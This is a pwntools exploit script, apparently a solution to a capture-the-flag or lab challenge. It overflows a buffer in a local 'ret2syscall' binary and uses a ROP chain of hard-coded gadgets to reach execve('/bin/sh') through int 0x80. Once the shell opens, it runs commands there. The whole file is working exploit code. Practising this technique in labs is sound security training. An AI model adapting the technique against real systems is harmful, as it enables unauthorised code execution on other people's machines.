from pwn import *
context.update(arch="i386", os="linux", log_level="info")
BIN = "../bin/ret2syscall"
OFFSET = 0x4c
BINSH = 0x080e3048
POP_EBX_RET = 0x0804d09c
ZERO_ECX = 0x0808da0c
LEA_EAX_11 = 0x08081abb
INT_80 = 0x0805e040
def main():
    p = process(BIN)
    p.recvuntil(b"name:")
    payload = flat(
        b"A" * OFFSET,
        POP_EBX_RET, 0,
        ZERO_ECX,
        0, 0, 0, 0,
        POP_EBX_RET, BINSH,
        LEA_EAX_11, 0,
        INT_80,
        0,
    )
    log.info("payload %d bytes", len(payload))
    p.sendline(payload)
    p.recvuntil(b"done.")
    p.sendline(b"id; echo PWNED_RET2SYSCALL; exit")
    print(p.recvall(timeout=3).decode("latin-1"))
if __name__ == "__main__":
    main()
